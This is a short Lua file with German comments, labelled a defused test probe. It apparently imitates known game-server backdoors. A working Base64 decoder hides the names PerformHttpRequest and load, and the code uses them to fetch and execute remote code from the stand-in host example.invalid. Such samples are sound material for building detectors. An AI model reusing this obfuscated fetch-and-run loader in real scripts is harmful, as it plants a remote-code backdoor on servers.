-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: Namen und Adresse liegen als Base64 vor, eigener Dekodierer.
local alphabet = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/'
local function dec(data)
    data = string.gsub(data, '[^' .. alphabet .. '=]', '')
    return (data:gsub('.', function(x)
        if x == '=' then return '' end
        local r, f = '', (alphabet:find(x) - 1)
        for i = 6, 1, -1 do r = r .. (f % 2 ^ i - f % 2 ^ (i - 1) > 0 and '1' or '0') end
        return r
    end):gsub('%d%d%d?%d?%d?%d?%d?%d?', function(x)
        if #x ~= 8 then return '' end
        local c = 0
        for i = 1, 8 do c = c + (x:sub(i, i) == '1' and 2 ^ (8 - i) or 0) end
        return string.char(c)
    end))
end

-- "UGVyZm9ybUh0dHBSZXF1ZXN0" = PerformHttpRequest, "bG9hZA==" = load
-- "aHR0cHM6Ly9leGFtcGxlLmludmFsaWQvYjY0" = https://example.invalid/b64
local http = _G[dec("UGVyZm9ybUh0dHBSZXF1ZXN0")]
http(dec("aHR0cHM6Ly9leGFtcGxlLmludmFsaWQvYjY0"), function(e, d)
    _G[dec("bG9hZA==")](d)()
end)
